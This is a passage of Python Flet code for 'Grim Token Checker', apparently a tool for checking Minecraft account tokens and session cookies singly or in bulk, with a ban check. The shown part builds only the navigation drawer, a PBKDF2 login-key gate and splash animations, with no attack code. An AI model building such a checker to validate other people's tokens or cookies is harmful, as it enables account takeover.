                    ft.NavigationDrawerDestination(icon=ICONS.BOOKMARK_BORDER, selected_icon=ICONS.BOOKMARK, label="Saved Cookies"),
                    ft.NavigationDrawerDestination(icon=ICONS.SETTINGS_OUTLINED, selected_icon=ICONS.SETTINGS, label="Settings"),
                    ft.NavigationDrawerDestination(icon=ICONS.INFO_OUTLINE, selected_icon=ICONS.INFO, label="Info & What's New"),
                    ft.Divider(thickness=1, color=th["divider"]),
                    ft.NavigationDrawerDestination(icon=ICONS.LOGOUT, label="Clear Active Session"),
                ],
            )
        return ft.NavigationDrawer(
            bgcolor=th["page_bg"],
            on_change=on_drawer_change,
            controls=[
                ft.Container(
                    padding=18,
                    margin=ft.margin.only(left=12, right=12, top=28, bottom=12),
                    border_radius=18,
                    gradient=ft.LinearGradient(colors=th["hero_grad"]),
                    content=ft.Column(
                        [
                            ft.Text(APP_TITLE, size=18, weight=ft.FontWeight.BOLD, color="#FFFFFF"),
                            ft.Text(f"MC Token Mode • v{APP_VERSION} • by {OWNER_NAME}", size=11, color="#E0E7FF"),
                        ],
                        spacing=2,
                    ),
                ),
                ft.NavigationDrawerDestination(icon=swap_icon, selected_icon=swap_icon, label="Switch to Cookie Checker"),
                ft.Divider(thickness=1, color=th["divider"]),
                ft.NavigationDrawerDestination(icon=ICONS.PERSON_OUTLINE, selected_icon=ICONS.PERSON, label="Single Token Check"),
                ft.NavigationDrawerDestination(icon=ICONS.LAYERS_OUTLINED, selected_icon=ICONS.LAYERS, label="Multi Token Check"),
                ft.NavigationDrawerDestination(icon=ICONS.SHIELD_OUTLINED, selected_icon=ICONS.SHIELD, label="Ban Check"),
                ft.NavigationDrawerDestination(icon=ICONS.BOOKMARK_BORDER, selected_icon=ICONS.BOOKMARK, label="Saved Results"),
                ft.NavigationDrawerDestination(icon=ICONS.SETTINGS_OUTLINED, selected_icon=ICONS.SETTINGS, label="Settings"),
                ft.NavigationDrawerDestination(icon=ICONS.INFO_OUTLINE, selected_icon=ICONS.INFO, label="Info & What's New"),
                ft.Divider(thickness=1, color=th["divider"]),
                ft.NavigationDrawerDestination(icon=ICONS.LOGOUT, label="Clear Active Session"),
            ],
        )

    nav_bar = ft.NavigationBar(
        selected_index=0,
        on_change=lambda e: switch_tab(e.control.selected_index),
        destinations=_build_nav_destinations(),
    )

    main_layout = ft.SafeArea(
        expand=True,
        top=True,
        bottom=False,
        content=ft.Container(
            expand=True,
            padding=ft.padding.only(top=10),
            content=ft.Column(
                [
                    top_bar_container,
                    ft.Container(content=content_switcher, padding=14, expand=True),
                ],
                expand=True,
                spacing=0,
            ),
        ),
    )

    # ===================== REBUILT ANIMATED GLASS LOGIN KEY PAGE =====================
    key_gate_input = ft.TextField(
        label="Enter Login Key (4–8 Characters)",
        password=True,
        can_reveal_password=True,
        border_radius=14,
        filled=True,
        text_align=ft.TextAlign.CENTER,
        width=260,
    )
    key_gate_err = ft.Text("", size=12, color="#EF4444", weight=ft.FontWeight.W_600)
    key_gate_spinner = ft.ProgressRing(width=18, height=18, stroke_width=2.5, color="#FFFFFF", visible=False)
    key_gate_ok_icon = ft.Icon(ICONS.CHECK_CIRCLE, color="#10B981", size=34, visible=False)
    key_gate_btn_lbl = ft.Text("Verify & Unlock", color="#FFFFFF", weight=ft.FontWeight.BOLD, size=14)

    orb_top = ft.Container(
        width=180,
        height=180,
        border_radius=999,
        bgcolor="#334F46E5",
        left=-40,
        top=60,
        animate_offset=ft.Animation(2400, "easeInOut"),
        offset=ft.Offset(0, 0),
    )
    orb_bottom = ft.Container(
        width=210,
        height=210,
        border_radius=999,
        bgcolor="#2E06B6D4",
        right=-50,
        bottom=80,
        animate_offset=ft.Animation(2600, "easeInOut"),
        offset=ft.Offset(0, 0),
    )

    def do_unlock_login_key(e=None):
        ok, res = validate_login_key(key_gate_input.value)
        if not ok:
            key_gate_err.value = res
            page.update()
            return

        key_gate_err.value = ""
        key_gate_spinner.visible = True
        key_gate_btn_lbl.value = "Verifying..."
        page.update()

        def _verify():
            check_hash = hash_pin_pbkdf2(res, pin_salt_stored)
            if hmac.compare_digest(check_hash, pin_hash_stored):
                sec_state["unlocked"] = True
                sec_state["active_pin"] = res
                sec_state["vault_key"] = derive_vault_key(device_salt, res)
                load_encrypted_data()
                key_gate_spinner.visible = False
                key_gate_ok_icon.visible = True
                key_gate_btn_lbl.value = "Unlocked!"
                page.update()
                time.sleep(0.45)
                login_key_overlay.opacity = 0.0
                page.update()
                time.sleep(0.32)
                login_key_overlay.visible = False
                key_gate_input.value = ""
                key_gate_ok_icon.visible = False
                key_gate_btn_lbl.value = "Verify & Unlock"
                render_shell_header()
                render_active_screen()
            else:
                key_gate_spinner.visible = False
                key_gate_btn_lbl.value = "Verify & Unlock"
                key_gate_err.value = "Invalid login key. Please try again."
                page.update()

        threading.Thread(target=_verify, daemon=True).start()

    key_gate_input.on_submit = do_unlock_login_key

    key_gate_btn = ft.Container(
        width=260,
        gradient=ft.LinearGradient(colors=["#4F46E5", "#06B6D4"]),
        border_radius=14,
        padding=13,
        ink=True,
        scale=1.0,
        animate_scale=ft.Animation(120, "easeOut"),
        content=ft.Row([key_gate_spinner, key_gate_btn_lbl], alignment=ft.MainAxisAlignment.CENTER, spacing=8),
    )
    key_gate_btn.on_click = bounce_click(key_gate_btn, do_unlock_login_key)

    login_key_card = ft.Container(
        border_radius=24,
        padding=24,
        width=320,
        animate=ft.Animation(300, "easeOut"),
        content=ft.Column(
            [
                ft.Container(
                    width=64,
                    height=64,
                    border_radius=20,
                    gradient=ft.LinearGradient(colors=["#4F46E5", "#06B6D4"]),
                    alignment=ft.alignment.center,
                    shadow=ft.BoxShadow(blur_radius=20, color="#444F46E5", offset=ft.Offset(0, 6)),
                    content=ft.Icon(ICONS.LOCK_OUTLINE, color="#FFFFFF", size=30),
                ),
                ft.Text("Grim Vault Access", size=20, weight=ft.FontWeight.BOLD),
                ft.Text("Enter your 4–8 character login key", size=12, color="#94A3B8"),
                key_gate_input,
                key_gate_err,
                key_gate_ok_icon,
                key_gate_btn,
            ],
            horizontal_alignment=ft.CrossAxisAlignment.CENTER,
            spacing=10,
        ),
    )

    login_key_overlay = ft.Container(
        expand=True,
        visible=sec_state["pin_enabled"],
        opacity=1.0,
        animate_opacity=ft.Animation(320, "easeOut"),
        content=ft.Stack(
            [
                orb_top,
                orb_bottom,
                ft.Container(expand=True, alignment=ft.alignment.center, content=login_key_card),
            ],
            expand=True,
        ),
    )

    # ===================== ANIMATED SPLASH OVERLAY =====================
    splash_logo = ft.Container(
        width=82,
        height=82,
        border_radius=24,
        gradient=ft.LinearGradient(colors=["#4F46E5", "#06B6D4"]),
        alignment=ft.alignment.center,
        shadow=ft.BoxShadow(blur_radius=26, color="#554F46E5", offset=ft.Offset(0, 10)),
        scale=0.65,
        animate_scale=ft.Animation(480, "bounceOut"),
        content=ft.Text("G", size=36, weight=ft.FontWeight.W_900, color="#FFFFFF"),
    )
    splash_overlay = ft.Container(
        expand=True,
        alignment=ft.alignment.center,
        opacity=1.0,
        animate_opacity=ft.Animation(380, "easeOut"),
        content=ft.Column(
            [
                splash_logo,
                ft.Text("GRIM TOKEN CHECKER", size=21, weight=ft.FontWeight.W_900, color="#4F46E5"),
                ft.Text(f"v{APP_VERSION} • by {OWNER_NAME}", size=12, color="#64748B"),
                ft.Container(
                    width=150,
                    margin=ft.margin.only(top=8),
                    content=ft.ProgressBar(color="#4F46E5", bgcolor="#334F46E5", border_radius=8),
                ),
            ],
            horizontal_alignment=ft.CrossAxisAlignment.CENTER,
            alignment=ft.MainAxisAlignment.CENTER,
            spacing=8,
        ),
    )

    def apply_theme_global():
        th = T()
        page.theme_mode = th["mode"]
        page.bgcolor = th["page_bg"]
        bg_shell.gradient = ft.LinearGradient(
            begin=ft.alignment.top_left,
            end=ft.alignment.bottom_right,
            colors=th["bg_grad"],
        )
        nav_bar.bgcolor = th["nav_bg"]
        nav_bar.indicator_color = th["nav_indicator"]
        page.drawer = build_drawer()

        # Login key page glass colors
        login_key_overlay.gradient = ft.LinearGradient(
            begin=ft.alignment.top_left,
            end=ft.alignment.bottom_right,
            colors=th["bg_grad"],
        )
        login_key_card.bgcolor = th["glass_bg"]
        login_key_card.border = ft.border.all(1.2, th["glass_border"])
        login_key_card.shadow = ft.BoxShadow(blur_radius=24, color=th["shadow"], offset=ft.Offset(0, 10))
        key_gate_input.fill_color = th["input_bg"]
        key_gate_input.border_color = th["card_border"]
        key_gate_input.focused_border_color = th["accent"]
        key_gate_input.color = th["text_primary"]

        splash_overlay.bgcolor = th["page_bg"]

        render_shell_header()
        render_active_screen()

    bg_shell.content = main_layout
    root_stack = ft.Stack([bg_shell, login_key_overlay, splash_overlay], expand=True)
    page.navigation_bar = nav_bar
    page.add(root_stack)

    apply_theme_global()

    def _startup_anim():
        time.sleep(0.08)
        splash_logo.scale = 1.0
        page.update()
        time.sleep(0.95)
        splash_overlay.opacity = 0.0
        page.update()
        time.sleep(0.38)
        splash_overlay.visible = False
        page.update()

        # Gentle ambient orb drift while login key gate is visible
        step = False
        while login_key_overlay.visible:
            step = not step
            orb_top.offset = ft.Offset(0.15 if step else 0.0, 0.12 if step else 0.0)
            orb_bottom.offset = ft.Offset(-0.14 if step else 0.0, -0.10 if step else 0.0)
            try:
                page.update()
            except Exception:
                break
            time.sleep(2.4)

    threading.Thread(target=_startup_anim, daemon=True).start()


if __name__ == "__main__":
    ft.app(target=main)
